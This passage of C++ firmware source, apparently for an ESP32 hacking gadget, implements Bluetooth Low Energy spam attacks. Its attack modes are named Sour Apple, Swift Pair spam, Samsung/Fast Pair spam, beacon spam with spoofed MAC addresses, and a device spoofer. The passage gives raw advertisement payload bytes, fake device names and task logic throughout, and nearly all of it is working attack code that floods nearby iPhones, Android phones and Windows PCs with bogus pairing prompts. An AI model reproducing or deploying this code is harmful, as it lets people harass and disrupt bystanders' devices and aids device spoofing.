  // The proven V1 packet has exactly 18 display-name bytes.
  char temp[33] = {0};
  std::snprintf(temp, sizeof(temp), "%s", message);
  if (strlen(temp) > kSwiftPairV1NameLength) {
    temp[kSwiftPairV1NameLength] = '\0';
  }
  std::snprintf(gSwiftPairMessage, sizeof(gSwiftPairMessage), "%s", temp);
  portEXIT_CRITICAL(&gSwiftPairMux);
}

void getSwiftPairMessage(char* message, size_t messageSize) {
  if (message == nullptr || messageSize == 0) return;
  portENTER_CRITICAL(&gSwiftPairMux);
  std::snprintf(message, messageSize, "%s", gSwiftPairMessage);
  portEXIT_CRITICAL(&gSwiftPairMux);
}

static void getCurrentSwiftPairMessage(char* out, size_t outSize) {
  if (out == nullptr || outSize == 0) return;
  portENTER_CRITICAL(&gSwiftPairMux);
  std::snprintf(out, outSize, "%s", gSwiftPairMessage);
  portEXIT_CRITICAL(&gSwiftPairMux);
}

static void bleAttackTask(void*) {
  resetPackets();
  const BleAttackType taskType = gActiveAttack;
  Serial.printf("[BLE-ATK] Task started, attack type=%d\n", (int)taskType);

  if (!bleInit()) {
    Serial.println("[BLE-ATK] Task: bleInit failed, exiting");
    gTaskStartupOk = false;
    if (gTaskStartSem != nullptr) xSemaphoreGive(gTaskStartSem);
    gActiveAttack = BleAttackType::None;
    gTaskRunning = false;
    gTaskStarting = false;
    gTaskHandle = nullptr;
    vTaskDelete(nullptr);
    return;
  }

  skull::radio::registerOwnerTask(xTaskGetCurrentTaskHandle());
  gTaskStartupOk = true;
  if (gTaskStartSem != nullptr) xSemaphoreGive(gTaskStartSem);

  while (gActiveAttack != BleAttackType::None) {
    if (ulTaskNotifyTake(pdTRUE, 0) > 0) {
      break;
    }
    const BleAttackType type = gActiveAttack;

    if (type == BleAttackType::SourApple) {
      int idx = gSourAppleIdx;
      uint8_t pl[31];
      memcpy(pl, kSourApplePayloads[idx], 31);
      randomizeBytes(pl, 19, 31);
      gSourAppleIdx = (idx + 1) % kSourAppleCount;
      sendPacket(pl, 31, 150);

    } else if (type == BleAttackType::SwiftPair) {
      // Exact V1 host/MAC/packet/timing path with readable bytes 7..24.
      char name[25] = {};
      generateRandomFunnyName(name, sizeof(name));

      if (sendSwiftPairTextOnce(name, kSwiftPairSpamBurstMs, "SwiftPair")) {
        incrementPackets();
      }
      if (gActiveAttack != BleAttackType::None) {
        vTaskDelay(pdMS_TO_TICKS(kSwiftPairInterBurstGapMs));
      }

    } else if (type == BleAttackType::SwiftPairMessage) {
      // The message app uses the same exact V1 one-shot transmitter as the
      // Swift Pair entries in BLE Spoofer.
      char name[25] = {0};
      getCurrentSwiftPairMessage(name, sizeof(name));
      if (name[0] == '\0') std::snprintf(name, sizeof(name), "%s", "Swift Pair");
      name[24] = '\0';

      const bool sendSucceeded = sendSwiftPairTextOnce(
          name, kSwiftPairSingleSendBurstMs, "SwiftPairMessage");
      if (sendSucceeded) {
        incrementPackets();
        publishSwiftPairMessageState(false, true, true);
        Serial.println("[BLE-ATK] SwiftPairMessage send SUCCESS");
      } else {
        publishSwiftPairMessageState(false, false, false);
        Serial.println("[BLE-ATK] SwiftPairMessage send FAILED");
      }
      gActiveAttack = BleAttackType::None;
      break;

    } else if (type == BleAttackType::Samsung) {
      // Android spam: alternate between Fast Pair service data and Samsung device-style payloads.
      if (random(0, 2) == 0) {
        static const uint32_t kAndroidFastPairIds[] = {
          0x06AE20, // Galaxy S21 5G
          0x05A9BC, // Galaxy S20+
          0x0577B1, // Galaxy S23 Ultra
          0x0E30C3, // Sony XM5
          0x2D7A23, // Sony WF-1000XM4
          0x9D7D42, // Galaxy S20
          0x99F098, // Galaxy S22 Ultra
          0x8B66AB, // Pixel Buds A-Series
        };
        const int kFPCount = sizeof(kAndroidFastPairIds) / sizeof(kAndroidFastPairIds[0]);
        uint32_t fpId = kAndroidFastPairIds[random(0, kFPCount)];
        uint8_t pl[14] = {
          0x02, 0x0a, 0x00,              // TX Power
          0x03, 0x03, 0x2c, 0xfe,        // Service UUID 0xFE2C (Google)
          0x06, 0x16, 0x2c, 0xfe,        // Service Data header
          static_cast<uint8_t>(fpId >> 16),
          static_cast<uint8_t>(fpId >> 8),
          static_cast<uint8_t>(fpId)
        };
        sendPacket(pl, 14, 60);
      } else {
        uint8_t pl[27] = {0x1a,0xff,0x75,0x00,0x01,0x00,0x02,0x00,0x01,0x01,0x00,0x03,0x00,0x43,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00};
        randomizeBytes(pl, 13, 27);
        sendPacket(pl, 27, 100);
      }

    } else if (type == BleAttackType::BeaconSpam) {
      // Optimized BLE beacon spam â€” maximizes visibility across iOS, Android, Windows
      // Rotates between 4 strategies per packet for best cross-platform coverage

      static const uint32_t kOuiList[] = {
        0x000000,0x000006,0x00000C,0x00005E,0x0000F8,0x000142,0x000143,
        0x00037F,0x0003BA,0x000B86,0x000C42,0x000FAC,0x001090,0x0012BB,
        0x001958,0x001977,0x004096,0x0050F2,0x0080C2,0x00904C,0x506F9A,
        0xAC233F,0x3C22FB,0x78D2E4,0xF0F61C,0x60F182,0xD83062,0x4C3275
      };
      static const char* const kNames[] = {
        "AirPods","iPhone","iPad","MacBook","Watch","Galaxy","Pixel",
        "Surface","Echo","Fire TV","Xbox","PS5","Bose QC","JBL Flip",
        "Tile","Smart TV","Ring","Nest","Hue Bridge","Sonos"
      };
      // GATT service UUIDs that trigger "Other Devices" on iOS
      static const char* const kServices[] = {
        "180F", // Battery â€” shows on iOS
        "180A", // Device Info â€” shows on iOS  
        "1800", // Generic Access â€” shows on iOS
        "1801", // Generic Attribute
        "180D", // Heart Rate â€” shows on iOS as health device
        "1810", // Blood Pressure
        "181C", // User Data
      };
      const int kOuiCount = sizeof(kOuiList)/sizeof(kOuiList[0]);
      const int kNameCount = sizeof(kNames)/sizeof(kNames[0]);
      const int kSvcCount = sizeof(kServices)/sizeof(kServices[0]);

      static int beaconStrategy = 0;

      // Full deinit/reinit with new MAC
      if (!skull::radio::ensureBleHost()) { vTaskDelay(pdMS_TO_TICKS(30)); continue; }
      setPower();


      // Random MAC from OUI list
      uint32_t oui = kOuiList[random(0, kOuiCount)];
      uint8_t mac[6] = {
        (uint8_t)(oui>>16),(uint8_t)(oui>>8),(uint8_t)oui,
        (uint8_t)random(0,256),(uint8_t)random(0,256),(uint8_t)random(0,256)
      };
      skull::radio::bleSetOwnAddrType(BLE_OWN_ADDR_RANDOM);
      skull::radio::bleSetOwnAddr(mac, BLE_ADDR_RANDOM);

      char devName[22];
      snprintf(devName, sizeof(devName), "%s-%04X",
        kNames[random(0, kNameCount)], (uint16_t)random(0, 0xFFFF));

      if (!skull::radio::bleAdvertiserExists()) continue;
      prepareAdvertisingSession(true, false);
      skull::radio::bleAdvertiserSetMinInterval(32);  // 20ms
      skull::radio::bleAdvertiserSetMaxInterval(48);  // 30ms

      switch (beaconStrategy % 3) {
        case 0: {
          // Strategy 1: Named connectable + Battery service (iOS "Other Devices")
          uint16_t vendor = random(0, 0x06E2);
          uint8_t mfg[4] = {(uint8_t)(vendor&0xFF),(uint8_t)(vendor>>8),(uint8_t)random(0,256),(uint8_t)random(0,256)};
          NimBLEAdvertisementData adv;
          adv.setFlags(0x06);
          adv.setName(devName);
          adv.setManufacturerData(std::string((char*)mfg, 4));
          NimBLEAdvertisementData scan;
          scan.setName(devName);
          scan.setCompleteServices(NimBLEUUID(kServices[random(0, kSvcCount)]));
          skull::radio::bleSetDeviceName(devName);
          skull::radio::bleAdvertiserSetData(adv);
          skull::radio::bleAdvertiserSetScanResponseData(scan);
          break;
        }
        case 1: {
          // Strategy 2: Health GATT — Heart Rate primary, Battery in scan response
          NimBLEAdvertisementData adv;
          adv.setFlags(0x06);
          adv.setName(devName);
          adv.setCompleteServices(NimBLEUUID("180D"));
          NimBLEAdvertisementData scan;
          scan.setName(devName);
          scan.setCompleteServices(NimBLEUUID("180F"));
          skull::radio::bleSetDeviceName(devName);
          skull::radio::bleAdvertiserSetData(adv);
          skull::radio::bleAdvertiserSetScanResponseData(scan);
          break;
        }
        case 2: {
          // Strategy 3: iBeacon — shows in beacon scanner apps on iOS
          uint8_t ib[26];
          ib[0]=0x1a; ib[1]=0xff; ib[2]=0x4c; ib[3]=0x00;
          ib[4]=0x02; ib[5]=0x15;
          for(int i=6;i<22;i++) ib[i]=(uint8_t)random(0,256);
          ib[22]=(uint8_t)random(0,256); ib[23]=(uint8_t)random(0,256);
          ib[24]=(uint8_t)random(0,256); ib[25]=(uint8_t)random(0,256);
          NimBLEAdvertisementData adv;
          adv.addData(ib, 26);
          prepareAdvertisingSession(false, true);
          skull::radio::bleAdvertiserSetMinInterval(32);
          skull::radio::bleAdvertiserSetMaxInterval(48);
          skull::radio::bleAdvertiserSetData(adv);
          break;
        }
      }
      beaconStrategy++;

      skull::radio::bleAdvertiserStart();
       vTaskDelay(pdMS_TO_TICKS(100));
        skull::radio::bleAdvertiserStop();

      // Store name for UI
      portENTER_CRITICAL(&gNameMux);
      strncpy(gLastBeaconName, devName, sizeof(gLastBeaconName)-1);
      gLastBeaconName[sizeof(gLastBeaconName)-1] = '\0';
      portEXIT_CRITICAL(&gNameMux);

      incrementPackets();
      if (readPackets() % 5 == 0)
        Serial.printf("[BLE-ATK] Beacon spam: %lu strat=%d\n",
          (unsigned long)readPackets(), beaconStrategy % 4);

    } else if (type == BleAttackType::SpamAll) {
      int mode = gSpamAllMode;
      if (mode == 0) {
        uint8_t pl[31];
        int idx = (uint8_t)esp_random() % kSourAppleCount;
        memcpy(pl, kSourApplePayloads[idx], 31);
        randomizeBytes(pl, 19, 31);
        sendPacket(pl, 31, 120);
      } else if (mode == 1) {
        char name[25] = {};
        generateRandomFunnyName(name, sizeof(name));
        if (sendSwiftPairTextOnce(name, kSwiftPairSpamBurstMs,
                                  "SpamAll SwiftPair")) {
          incrementPackets();
        }
      } else {
        // Android spam payload: choose between Fast Pair and Samsung-style device data.
        if (random(0, 2) == 0) {
          static const uint32_t kAndroidFastPairIds[] = {
            0x06AE20, // Galaxy S21 5G
            0x05A9BC, // Galaxy S20+
            0x0577B1, // Galaxy S23 Ultra
            0x0E30C3, // Sony XM5
            0x2D7A23, // Sony WF-1000XM4
            0x9D7D42, // Galaxy S20
            0x99F098, // Galaxy S22 Ultra
            0x8B66AB, // Pixel Buds A-Series
          };
          const int kFPCount = sizeof(kAndroidFastPairIds) / sizeof(kAndroidFastPairIds[0]);
          uint32_t fpId = kAndroidFastPairIds[random(0, kFPCount)];
          uint8_t pl[14] = {
            0x02, 0x0a, 0x00,
            0x03, 0x03, 0x2c, 0xfe,
            0x06, 0x16, 0x2c, 0xfe,
            static_cast<uint8_t>(fpId >> 16),
            static_cast<uint8_t>(fpId >> 8),
            static_cast<uint8_t>(fpId)
          };
          sendPacket(pl, 14, 100);
        } else {
          uint8_t pl[27] = {0x1a,0xff,0x75,0x00,0x01,0x00,0x02,0x00,0x01,0x01,0x00,0x03,0x00,0x43,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00};
          randomizeBytes(pl, 13, 27);
          sendPacket(pl, 27, 100);
        }
      }
      gSpamAllMode = (mode + 1) % 3;

    } else if (type == BleAttackType::Spoofer) {
      // Single-shot: send once then stop
      int dev = gSpooferDevice;
      const SpooferDevice& d = kSpooferDevices[dev];
      // pl buffer sized for largest payload
      uint8_t pl[32] = {};
      memcpy(pl, d.payload, d.length);
      // Only randomize proximity pairing (AirPods/Beats) â€” NOT Apple TV/HomePod prompts
      // Apple TV/HomePod payloads are fixed-format and must not be randomized
      if (d.length == 31) randomizeBytes(pl, 19, 31);       // AirPods/Beats
      else if (d.length == 27) randomizeBytes(pl, 13, 27);  // Samsung

      // Detect Microsoft Swift Pair entries and rebuild them using the selected
      // readable label in the same raw manufacturer advertisement Windows reads.
      bool isApplePrompt = (d.length == 23);
      bool isSwiftPairMfg = (d.length >= 7 && pl[1] == 0xFF && pl[2] == 0x06 && pl[6] == 0x80);
      if (isSwiftPairMfg) {
        // BLE Spoofer is only the app label. The selected entry is sent once
        // through the same exact V1 Swift Pair path as the dedicated app.
        if (sendSwiftPairTextOnce(d.name, kSwiftPairSingleSendBurstMs,
                                  "Spoofer SwiftPair")) {
          incrementPackets();
        }
      } else {
        // Non-SwiftPair behavior: send as before (randomized MACs when applicable)
        // SwiftPair (25) and Apple TV (23): DO NOT randomize -- name bytes must stay intact
        // Every BLE Spoofer selection is click-to-send: transmit once, then
        // end the task immediately. No multi-second or repeated send timer.
        sendPacket(pl, d.length, kBleClickSendMs, isApplePrompt);
      }
      gActiveAttack = BleAttackType::None;
      break;
    }
  }

  // If the task was canceled before publishing a result, report a failed send.
  if (taskType == BleAttackType::SwiftPairMessage && swiftPairMessageSendIsInProgress()) {
    publishSwiftPairMessageState(false, false, false);
  }

  // Cleanup
  Serial.printf("[BLE-ATK] Task ending, total packets=%lu\n", (unsigned long)readPackets());
  if (skull::radio::bleAdvertiserExists() && skull::radio::bleAdvertiserIsAdvertising()) {
    skull::radio::bleAdvertiserStop();
  }
  skull::radio::bleAdvertiserReset();
  gActiveAttack = BleAttackType::None;
  gTaskRunning = false;
  gTaskStarting = false;
  gTaskStartupOk = false;
  gTaskHandle = nullptr;
  skull::radio::confirmShutdown();
  Serial.println("[BLE-ATK] Cleanup complete");
  vTaskDelete(nullptr);
}

static bool startTask(BleAttackType type) {
  ensureTaskSync();

  if (gTaskHandle != nullptr || gTaskRunning || gTaskStarting) {
    Serial.printf("[BLE-ATK] Stopping previous task handle=%p running=%d starting=%d\n",
                  gTaskHandle, (int)gTaskRunning, (int)gTaskStarting);
    gActiveAttack = BleAttackType::None;
    if (!skull::radio::requestOwnerStop(5000)) {
      Serial.println("[BLE-ATK] ERROR: refusing to start new task after shutdown timeout");
      return false;
    }
    if (skull::radio::bleStackInitialized()) {
      skull::radio::releaseBle();
      vTaskDelay(pdMS_TO_TICKS(50));
    }
  }

  vTaskDelay(pdMS_TO_TICKS(50));
  xSemaphoreTake(gTaskStartSem, 0);
  resetPackets();
  if (type == BleAttackType::SwiftPairMessage) {
    publishSwiftPairMessageState(true, true, false);
  }
  gActiveAttack = type;
  gTaskHandle = nullptr;
  gTaskRunning = false;
  gTaskStarting = true;
  // Identity rotation is performed by the worker only after RadioManager has
  // initialized the BLE host. Never issue HCI address commands from this UI task.
  gTaskStartupOk = false;
  Serial.printf("[BLE-ATK] Launching task type=%d on core 0\n", (int)type);
  BaseType_t rc = xTaskCreatePinnedToCore(bleAttackTask, "BLEAtk", 6144, nullptr, 1, &gTaskHandle, 0);
  if (rc != pdPASS || gTaskHandle == nullptr) {
    Serial.println("[BLE-ATK] ERROR: failed to create BLE attack task");
    gActiveAttack = BleAttackType::None;
    gTaskStarting = false;
    gTaskHandle = nullptr;
    return false;
  }

  if (xSemaphoreTake(gTaskStartSem, pdMS_TO_TICKS(5000)) != pdTRUE) {
    Serial.printf("[BLE-ATK] ERROR: startup ack timeout handle=%p\n", gTaskHandle);
    gActiveAttack = BleAttackType::None;
    gTaskStarting = false;
    skull::radio::requestOwnerStop(5000);
    return false;
  }

  if (!gTaskStartupOk || gTaskHandle == nullptr) {
    Serial.println("[BLE-ATK] ERROR: task startup failed before running");
    gActiveAttack = BleAttackType::None;
    gTaskStarting = false;
    return false;
  }

  gTaskRunning = true;
  gTaskStarting = false;
  return true;
}

static void stopTask() {
  gActiveAttack = BleAttackType::None;
  if (gTaskHandle != nullptr || gTaskRunning || gTaskStarting) {
    if (!skull::radio::requestOwnerStop(5000)) {
      Serial.println("[BLE-ATK] ERROR: stop timeout; leaving radio unchanged");
      return;
    }
  }
  if (skull::radio::bleStackInitialized()) {
    skull::radio::releaseBle();
  }
  gTaskRunning = false;
  gTaskStarting = false;
  gTaskStartupOk = false;
  gTaskHandle = nullptr;
  resetPackets();
}

// ==================== PUBLIC API ====================
void initSourApple()     { gSourAppleIdx = 0; startTask(BleAttackType::SourApple); }
void updateSourApple()   {}  // no-op: task runs itself
void stopSourApple()     { stopTask(); }
uint32_t getSourApplePacketsSent() { return readPackets(); }

void initSwiftPairSpam() { startTask(BleAttackType::SwiftPair); }
void updateSwiftPairSpam() {}
void stopSwiftPairSpam() { stopTask(); }
uint32_t getSwiftPairPacketsSent() { return readPackets(); }

void initSwiftPairMessage() {
  if (!startTask(BleAttackType::SwiftPairMessage)) {
    publishSwiftPairMessageState(false, false, false);
  }
}
void updateSwiftPairMessage() {}
void stopSwiftPairMessage() { stopTask(); }
uint32_t getSwiftPairMessagePacketsSent() { return readPackets(); }

void initSamsungSpam()   { startTask(BleAttackType::Samsung); }
void updateSamsungSpam() {}
void stopSamsungSpam()   { stopTask(); }
uint32_t getSamsungPacketsSent() { return readPackets(); }

void initBLEBeaconSpam() { startTask(BleAttackType::BeaconSpam); }
void updateBLEBeaconSpam() {}
void stopBLEBeaconSpam() { stopTask(); }
uint32_t getBLEBeaconSpamPacketsSent() { return readPackets(); }
void getBLEBeaconSpamLastName(char* out, size_t outSize) {
  portENTER_CRITICAL(&gNameMux);
  strncpy(out, gLastBeaconName, outSize - 1);
  out[outSize - 1] = '\0';
  portEXIT_CRITICAL(&gNameMux);
}

void initBTSpamAll()     { gSpamAllMode = 0; startTask(BleAttackType::SpamAll); }
void updateBTSpamAll()   {}
void stopBTSpamAll()     { stopTask(); }
uint32_t getBTSpamAllPacketsSent() { return readPackets(); }

void initBLESpoofer()    { /* nothing â€” task started per-send */ }
void updateBLESpoofer()  {
  // Called by bleSendSpooferDevice() â€” fires single-shot task
  if (!gTaskRunning && !gTaskStarting && gTaskHandle == nullptr) startTask(BleAttackType::Spoofer);
}
void stopBLESpoofer()    { stopTask(); }
uint32_t getBLESpooferPacketsSent() { return readPackets(); }

void setBLESpooferDevice(int idx) {
  if (idx >= 0 && idx < kSpooferCount) gSpooferDevice = idx;
}
int  getBLESpooferDevice()      { return gSpooferDevice; }
bool isBLESpooferMenuMode()     { return true; }
void setBLESpooferMenuMode(bool) {}

const char* getBLESpooferDeviceName(int idx) {
  if (idx >= 0 && idx < kSpooferCount) return kSpooferDevices[idx].name;
  return "UNKNOWN";
}
int getBLESpooferDeviceCount() { return kSpooferCount; }

bool isBLEAttackRunning()  { return gTaskRunning || gTaskStarting || gTaskHandle != nullptr; }
void shutdownBLEAttacks()  { stopTask(); }

// ==================== SWIFT PAIR MESSAGE COUNTER API ====================
bool isSwiftPairMessageCounterUpdated() {
  bool value;
  portENTER_CRITICAL(&gSwiftPairMessageCounterMux);
  value = gSwiftPairMessageCounterUpdated;
  portEXIT_CRITICAL(&gSwiftPairMessageCounterMux);
  return value;
}

void clearSwiftPairMessageCounterUpdated() {
  portENTER_CRITICAL(&gSwiftPairMessageCounterMux);
  gSwiftPairMessageCounterUpdated = false;
  portEXIT_CRITICAL(&gSwiftPairMessageCounterMux);
}

bool isSwiftPairMessageSendInProgress() {
  return swiftPairMessageSendIsInProgress();
}

uint32_t getSwiftPairMessageSuccessfulSends() {
  uint32_t value;
  portENTER_CRITICAL(&gSwiftPairMessageCounterMux);
  value = gSwiftPairMessageSuccessfulSends;
  portEXIT_CRITICAL(&gSwiftPairMessageCounterMux);
  return value;
}

bool getSwiftPairMessageLastSendSucceeded() {
  bool value;
  portENTER_CRITICAL(&gSwiftPairMessageCounterMux);
  value = gSwiftPairMessageLastSendSucceeded;
  portEXIT_CRITICAL(&gSwiftPairMessageCounterMux);
  return value;
}

void resetSwiftPairMessageCounters() {
  portENTER_CRITICAL(&gSwiftPairMessageCounterMux);
  gSwiftPairMessageSuccessfulSends = 0;
  gSwiftPairMessageSendInProgress = false;
  gSwiftPairMessageLastSendSucceeded = true;
  gSwiftPairMessageCounterUpdated = false;
  portEXIT_CRITICAL(&gSwiftPairMessageCounterMux);
}

// Legacy stubs (called from old code paths â€” no-op now)
bool initBLEForAttacks()   { return true; }
bool bleReinitWithRandomMac() { return true; }

}  // namespace skull
